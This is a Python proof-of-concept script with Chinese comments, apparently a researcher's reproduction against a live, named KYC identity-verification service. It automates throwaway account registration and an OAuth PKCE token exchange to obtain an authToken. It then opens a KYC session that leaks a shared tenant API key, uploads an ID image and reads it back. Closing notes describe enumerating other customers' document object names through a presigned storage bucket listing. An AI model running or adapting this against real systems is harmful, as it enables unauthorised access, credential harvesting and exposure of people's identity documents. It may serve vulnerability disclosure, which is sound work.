#!/usr/bin/env python3
# 匿名自助注册 → PKCE → BFF 换 Tecalis authToken → ms-kyc 自建 KYC 会话 → 上传/回读证件
# 依赖: pip install curl_cffi ; 需要一张证件照 JPEG (ID.jpg)
# 复现环境：直连公网，无需目标国出口；本机挂代理时注意关 trust_env / trust_env=False
import json, re, base64, hashlib, secrets
from curl_cffi import requests as creq

B   = "https://<identity-host>"      # [占位] ASP.NET Core Identity + IdentityServer 域
BFF = "https://<bff-host>"           # [占位] BFF 直连域
KYC = "https://ms-kyc.identity.tecalis.com"
RED = "<app-scheme>:/authenticated"  # [占位] 取自 SPA bundle 的 redirect_uri
CID = "<public-client-id>"           # [占位] 公开 client_id（无 client_secret）
UA  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def h_k():
    return {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Content-Type": "application/json",
            "Origin": KYC, "Referer": KYC + "/"}

def pkce():
    v = base64.urlsafe_b64encode(secrets.token_bytes(32)).decode().rstrip("=")
    c = base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).decode().rstrip("=")
    return v, c

# 1) 匿名自助注册（无邀请码/无 CAPTCHA；实测注册不校验邮箱可达性）
s = creq.Session(impersonate="chrome", timeout=45)
s.headers.update({"User-Agent": UA, "Accept-Language": "es-ES,es;q=0.9"})
html = s.get(B + "/Account/Register").text
af = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', html).group(1)
email = "probe" + secrets.token_hex(5) + "@<MAILBOX_DOMAIN>"
pw = "Ex!" + secrets.token_hex(6)
r = s.post(B + "/Account/RegisterWithoutUsername",
           data={"Email": email, "Password": pw, "ConfirmPassword": pw, "__RequestVerificationToken": af},
           headers={"Referer": B + "/Account/Register"})
print("[register]", r.status_code, len(r.content), "exito" in r.text)
# 判据：200 / ~3.8KB，含「Cuenta creada con éxito」，Set-Cookie .AspNetCore.Identity.Application + idsrv.session

# 2) 授权码 + PKCE（公开客户端）
v, c = pkce()
r = s.post(B + "/connect/authorize", allow_redirects=False, data={
    "client_id": CID, "response_type": "code", "scope": "openid profile offline_access bff roles email",
    "redirect_uri": RED, "state": secrets.token_hex(8), "nonce": secrets.token_hex(8),
    "code_challenge": c, "code_challenge_method": "S256"})
code = re.search(r"[?&]code=([^&]+)", r.headers.get("Location", "")).group(1)
tok = creq.post(B + "/connect/token", impersonate="chrome", timeout=30,
                headers={"Accept": "application/json", "User-Agent": UA},
                data={"grant_type": "authorization_code", "code": code, "redirect_uri": RED,
                      "client_id": CID, "code_verifier": v}).json()
at = tok["access_token"]; print("[token]", bool(at), tok.get("expires_in"))
# 硬条件：scope 必须含 bff，否则第 3 步 401

# 3) BFF 换 Tecalis authToken（只认 Bearer access_token；路径拼写 IndentityToken 少个 t）
atk = creq.get(BFF + "/bff/api/clients/tecalis/IndentityToken", impersonate="chrome", timeout=30,
               headers={"User-Agent": UA, "Authorization": f"Bearer {at}"}).json()["authToken"]
print("[bff authToken]", len(atk))
# 判据 200 / ~646B {"authToken":"<约572字符>","authId":"<46字符>"}
# 失败对照：旧 token→401/0B；X-Api-Key 载体→401；POST→405；/IdentityToken 正常拼写→404

# 4) ms-kyc /login 建全新 KYC 操作会话（回吐 jwt + 租户 apiKey）
L = creq.post(KYC + "/login", headers=h_k(), json={"auth_token": atk}, impersonate="chrome", timeout=30).json()
print("[login]", L.get("code"), L.get("message"), "uuid", L.get("uuid"), "apiKey", L.get("apiKey"))
jwt = L["jwt"]
# 判据 200 {"code":200,"message":"Login correcto","jwt":"<约600字符>","uuid":"<op uuid>","apiKey":"<32字符租户 Key>"}
# 注意：apiKey 是租户级共享 Key，/login 会回吐给任意持 authToken 者 —— 单独可提报的泄露面
# 400 "Ya existe una operación con estado final" → 换新注册账号/新 authToken

# 5) 自建操作 + 上传证件 + 回读
a0 = creq.post(KYC + "/alt-customer", headers=h_k(), json={"auth_token": atk}, impersonate="chrome", timeout=30).json()
print("[alt before]", a0["data"]["status"], a0["data"]["op_uuid"])
# 期望 status=VERIFICATION PENDING、customer=false、images 各数组为空

img = base64.b64encode(open("ID.jpg", "rb").read()).decode()
HJ = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Content-Type": "application/json",
      "Origin": KYC, "Referer": KYC + "/", "Authorization": "Bearer " + jwt}
for m in ("ReadMrz", "Images"):
    rr = creq.post(KYC + "/validation", headers=HJ, json={"method": m, "img": img}, impersonate="chrome", timeout=45)
    print("[validation]", m, rr.status_code, rr.text[:160])

a1 = creq.post(KYC + "/alt-customer", headers=h_k(), json={"auth_token": atk}, impersonate="chrome", timeout=30).json()
d = a1["data"]; print("[customer]", json.dumps(d.get("customer"), ensure_ascii=False)[:300])
for k, vv in (d.get("images") or {}).items():
    if isinstance(vv, list) and vv and vv[0].startswith("http"):
        g = creq.get(vv[0], impersonate="chrome", timeout=60)
        print("[readback]", k, g.status_code, len(g.content), hashlib.sha256(g.content).hexdigest())
json.dump({"authToken": atk, "login": L, "alt": a1}, open("kyc_result.json", "w"), ensure_ascii=False)

# ---------- 边界实测（省轮次，别重复踩） ----------
# B1 跨 auth_token 读取不成立：换第二个账号拿 token#2 调 /alt-customer → 只返回它自己的 op_uuid
#    → token 与 KYC 操作 1:1 绑定，不存在跨客户遍历
# B2 /validation 必须带 /login 返回的 jwt：只带 auth_token → 400 {"code":400,"message":{"code":404,"message":"Resource not found"}}
#    Doc/extractions/Selfie/POL 等同构；随机字节 img 也是同样 400
# B3 GCS 临时桶列举签名可跨操作：images.temp 预签名 GET → 200 一段 ListBucketResult(Name=ms-kyc_temporal-pro)，
#    一页 1000 Key / 256 个操作 uuid（images/POL、images/OCR、images/ocr_front 等前缀）；
#    但他人对象逐条 GET → 403 (428B)；带 NextMarker 翻页 → 400 ExpiredToken（签名约 60s 过期）
#    → 有对象名枚举面，无对象内容读取面，拿不到真实客户影像
# B4 /alt-customer 不校验令牌有效期 → 见 kb 条目 tecalis-ms-kyc-alt-customer-auth-token-kyc-images-token-life